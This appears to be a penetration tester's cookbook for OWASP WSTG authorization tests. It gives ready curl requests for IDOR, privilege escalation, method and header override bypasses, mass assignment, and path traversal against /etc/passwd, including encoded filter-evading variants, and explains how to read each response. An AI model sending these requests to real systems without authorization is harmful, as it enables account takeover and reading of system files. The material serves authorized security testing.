# Authorization Testing Cookbook

Concrete recipes for every WSTG-ATHZ test (IDOR/BOLA, Auth Schema Bypass, Privilege Escalation, Path Traversal).
Substitute real in-scope values for `<url>`, `<USER_A_TOKEN>`, `<USER_B_TOKEN>`, and object IDs.

---

## 1. BOLA / IDOR — Object Access (WSTG-ATHZ-01, API1:2023)

### Baseline: User A accesses User A's object
```bash
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/orders/1001' \
  -H 'Authorization: Bearer <USER_A_TOKEN>'
```

### Test: User A accesses User B's object (IDOR probe)
```bash
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/orders/1002' \
  -H 'Authorization: Bearer <USER_A_TOKEN>'
```

### Analysis
- `200 OK` returning User B's details -> **BOLA/IDOR Vulnerability Confirmed (High/Critical)**.
- `403 Forbidden` / `401 Unauthorized` -> Access control enforced properly (Clean).
- `200 OK` returning empty object `{}` -> Inconclusive (Verify if object 1002 exists for User B).
- `200 OK` returning User A's details -> ID parameter is ignored, session-bound lookup used (Clean).

---

## 2. Horizontal Privilege Escalation — Mutations (WSTG-ATHZ-01)

### Modify another user's profile/resource
```bash
curl -sS -X PUT -w '\n%{http_code}' --max-time 15 '<url>/api/users/user-b-id' \
  -H 'Authorization: Bearer <USER_A_TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"email":"user_a_takeover@example.com"}'
```

### Analysis
- `200 OK` / `204 No Content` and user B's profile reflects the edit -> **Unauthorized Modification (Critical)**.
- `403 Forbidden` -> Clean.

---

## 3. Vertical Privilege Escalation — Forced Browsing (WSTG-ATHZ-03, API5:2023)

### Regular user session targeting admin endpoints
```bash
# Request admin analytics / user management
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/admin/users' \
  -H 'Authorization: Bearer <REGULAR_USER_TOKEN>'

# Request admin configuration endpoint
curl -sS -w '\n%{http_code}' --max-time 15 '<url>/api/v1/config/system' \
  -H 'Authorization: Bearer <REGULAR_USER_TOKEN>'
```

### Analysis
- `200 OK` with sensitive administrative data or user lists -> **Vertical Privilege Escalation (Critical)**.
- `403 Forbidden` -> Clean.

---

## 4. HTTP Method Tampering & Schema Bypass (WSTG-ATHZ-02)

### Endpoint method variation testing
```bash
# Baseline blocked
curl -sS -X POST -w '\n%{http_code}' --max-time 15 '<url>/api/admin/settings' \
  -H 'Authorization: Bearer <USER_TOKEN>'

# Alternate HTTP methods
curl -sS -X GET -w '\n%{http_code}' --max-time 15 '<url>/api/admin/settings' \
  -H 'Authorization: Bearer <USER_TOKEN>'

curl -sS -X PUT -w '\n%{http_code}' --max-time 15 '<url>/api/admin/settings' \
  -H 'Authorization: Bearer <USER_TOKEN>'

curl -sS -X PATCH -w '\n%{http_code}' --max-time 15 '<url>/api/admin/settings' \
  -H 'Authorization: Bearer <USER_TOKEN>'
```

### Header-based path overrides
```bash
curl -sS -X GET -w '\n%{http_code}' --max-time 15 '<url>/public/profile' \
  -H 'Authorization: Bearer <USER_TOKEN>' \
  -H 'X-Original-URL: /api/admin/settings'

curl -sS -X GET -w '\n%{http_code}' --max-time 15 '<url>/public/profile' \
  -H 'Authorization: Bearer <USER_TOKEN>' \
  -H 'X-Rewrite-URL: /api/admin/settings'
```

### Analysis
- Alternate method or header override bypasses `403` and executes action -> **Auth Schema Bypass (High/Critical)**.

---

## 5. Mass Assignment / Privilege Property Escalation (API3:2023)

### Injecting administrative / unexposed fields
```bash
curl -sS -X POST -w '\n%{http_code}' --max-time 15 '<url>/api/users/me' \
  -H 'Authorization: Bearer <USER_TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"User A", "role":"admin", "isAdmin":true, "isVerified":true}'
```

### Verification query
```bash
curl -sS --max-time 15 '<url>/api/users/me' \
  -H 'Authorization: Bearer <USER_TOKEN>'
```

### Analysis
- Modified response or subsequent lookup shows `"role": "admin"` or `"isAdmin": true` -> **Mass Assignment Privilege Escalation (Critical)**.

---

## 6. Directory / Path Traversal (WSTG-ATHZ-04)

### File retrieval path manipulation
```bash
curl -sS --max-time 15 '<url>/api/download?file=../../../../etc/passwd'
curl -sS --max-time 15 '<url>/api/download?file=..%252f..%252f..%252fetc%252fpasswd'
curl -sS --max-time 15 '<url>/api/download?file=....//....//....//etc/passwd'
```

### Analysis
- Response body contains `root:x:0:0:` -> **Path Traversal / Local File Inclusion (High/Critical)**.
- `400 Bad Request` / `403 Forbidden` / `404 Not Found` without file content -> Clean.
